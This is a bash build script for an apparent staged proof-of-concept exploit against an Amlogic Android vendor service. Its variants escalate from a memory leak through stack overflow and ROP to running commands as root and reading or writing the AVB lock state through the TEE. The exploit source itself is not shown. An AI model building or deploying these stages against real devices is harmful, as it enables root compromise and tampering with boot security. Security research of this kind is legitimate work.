#!/usr/bin/env bash
# Build script for the Tier 2 #1 SSM proof-of-concept (offline only).
#
# Produces (in build/):
#   libssmpoc-info.so              stage 0  (info, read-only)
#   libssmpoc-leak.so              stage 1  (DEFAULT, non-destructive leak+restore)
#   libssmpoc-overflow-canary.so   stage 2  mode 1 (wrong canary -> daemon abort)
#   libssmpoc-overflow-lr.so       stage 2  mode 2 (correct canary + poisoned LR)
#   libssmpoc-rop.so               stage 3  ROP -> system(cmd) as uid 0
#   libssmpoc-probe.so             stage 4  ROP + read-only tee/block probe
#   libssmpoc-tee.so               stage 5  /dev/tee0 AVB TA READ_LOCK_STATE
#   libssmpoc-teewrite.so          stage 6  /dev/tee0 AVB TA WRITE_LOCK_STATE
#                                  (locked/green unit only, explicit approval)
#   ssmpoc-<variant>               standalone PIE binaries holding the same code
#
# Toolchain note (reproducibility):
#   The NDK r27c zip in ../poc_f01/toolchain/ndk.zip carries x86-64 host
#   binaries. This container's host is arm64 and cannot execute x86-64
#   binaries (no /lib64/ld-linux-x86-64.so.2, no qemu). We therefore use the
#   host-native clang/lld (Debian clang 21, arm64) as a cross-compiler with
#   the NDK r27c sysroot and NDK clang-18 resource directory (builtins for
#   armv7a-linux-androideabi34). Resulting ELFs are identical in format:
#   ELF 32-bit LSB shared object, ARM, Android 34.
#   The clang binaries extracted from ndk.zip live in toolchain/ndk/bin/ for
#   reference/other hosts; they are not executed here.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT"

P1="${P1:-$ROOT/../poc_f01}"
NDK_PRE="$P1/toolchain/android-ndk-r27c/toolchains/llvm/prebuilt/linux-x86_64"
SYSROOT="$NDK_PRE/sysroot"
RESOURCE_DIR="$NDK_PRE/lib/clang/18"

CLANG="${CLANG:-clang++}"
CC="${CC:-clang}"
TARGET="${TARGET:-armv7a-linux-androideabi34}"

VENDOR_LIBS="$ROOT/../trees/vendor/lib"
DEV_LIBS="$ROOT/../trees/system/system/lib"

INCLUDES=(
  -I "$P1/aosp_include/libhidl_base"
  -I "$P1/aosp_include"
  -isystem "$P1/aosp_include/libcxx"
  -nostdinc++
)

COMMON=(
  --target="$TARGET"
  --sysroot="$SYSROOT"
  --rtlib=compiler-rt
  -resource-dir "$RESOURCE_DIR"
  "${INCLUDES[@]}"
  -O2 -g -fno-omit-frame-pointer -fPIC
  -Wall -Wextra -Wno-unused-parameter
)

LINK_LIBS=(
  -nostdlib++
  -L "$ROOT/libs"
  -Wl,--allow-shlib-undefined
  -l:libsysctl_v11.so
  -l:libsysctl_v10.so
  -l:libhidlbase.so
  -l:libc++.so
  -l:libutils.so
  -l:libcutils.so
  -l:libbase.so
  -l:libvndksupport.so
  -l:liblog.so
  -ldl -lm
)

mkdir -p libs build

echo "[*] staging prebuilt libraries into libs/"
cp "$VENDOR_LIBS/vendor.amlogic.hardware.systemcontrol@1.0.so" libs/libsysctl_v10.so
cp "$VENDOR_LIBS/vendor.amlogic.hardware.systemcontrol@1.1.so" libs/libsysctl_v11.so
patchelf --set-soname libsysctl_v10.so libs/libsysctl_v10.so
patchelf --set-soname libsysctl_v11.so libs/libsysctl_v11.so
patchelf --replace-needed "vendor.amlogic.hardware.systemcontrol@1.0.so" \
          "libsysctl_v10.so" libs/libsysctl_v11.so

for l in libhidlbase.so libbase.so libutils.so libcutils.so libvndksupport.so \
         libc++.so liblog.so; do
  cp "$DEV_LIBS/$l" "libs/$l"
done

echo "[*] building libdl_android.so stub"
"$CC" --target="$TARGET" --sysroot="$SYSROOT" -O2 -fPIC -shared -nostdlib \
  -Wl,-soname,libdl_android.so -Wl,-z,now -Wl,-z,relro \
  -Wl,--version-script="$ROOT/src/dl_android.map" \
  src/dl_android_stub.c -o libs/libdl_android.so

echo "[*] extracting classes.dex from the proven F-01 APK"
F01_APK="${F01_APK:-$ROOT/../poc_f01/build/f01poc-sdk34.apk}"
python3 - "$F01_APK" "$ROOT/libs/classes.dex" <<'PY'
import sys, zipfile
src, dst = sys.argv[1], sys.argv[2]
with zipfile.ZipFile(src) as z:
    data = z.read("classes.dex")
with open(dst, "wb") as f:
    f.write(data)
print("classes.dex:", len(data), "bytes")
PY

build_variant() {
  local variant="$1" stage="$2" mode="$3"
  echo "[*] building build/libssmpoc-$variant.so (SSM_STAGE=$stage SSM_OVERFLOW_MODE=$mode)"
  "$CLANG" "${COMMON[@]}" -shared -DF01_JNI_ONLY -DSSM_JNI_ONLY \
    -DSSM_STAGE="$stage" -DSSM_OVERFLOW_MODE="$mode" \
    src/ssm_client.cpp src/jni_bridge.cpp \
    -o "build/libssmpoc-$variant.so" "${LINK_LIBS[@]}"
  echo "[*] building build/ssmpoc-$variant (standalone PIE)"
  "$CLANG" "${COMMON[@]}" -fPIE -pie \
    -DSSM_STAGE="$stage" -DSSM_OVERFLOW_MODE="$mode" \
    src/ssm_client.cpp \
    -o "build/ssmpoc-$variant" "${LINK_LIBS[@]}"
}

build_variant info 0 1
build_variant leak 1 1
build_variant overflow-canary 2 1
build_variant overflow-lr 2 2
build_variant rop 3 1
build_variant probe 4 1
build_variant tee 5 1
build_variant teewrite 6 1

echo
echo "=== artifacts ==="
ls -la build/libssmpoc-*.so build/ssmpoc-info build/ssmpoc-leak \
       build/ssmpoc-overflow-canary build/ssmpoc-overflow-lr build/ssmpoc-rop \
       build/ssmpoc-probe build/ssmpoc-tee build/ssmpoc-teewrite \
       2>/dev/null || true
file build/libssmpoc-*.so 2>/dev/null || true
echo
echo "=== JNI symbol exported (expect Java_com_f01_poc_MainActivity_runPoc) ==="
nm -D --defined-only build/libssmpoc-leak.so | grep -E 'Java_com_f01_poc_MainActivity_runPoc' || true
echo
echo "=== undefined HIDL symbols (expect V1_1::ISystemControl::getService) ==="
nm -u build/libssmpoc-leak.so | grep -E 'ISystemControl|systemcontrol' || true
echo
echo "=== DT_NEEDED ==="
readelf -dW build/libssmpoc-leak.so | grep NEEDED || true

echo "[*] done"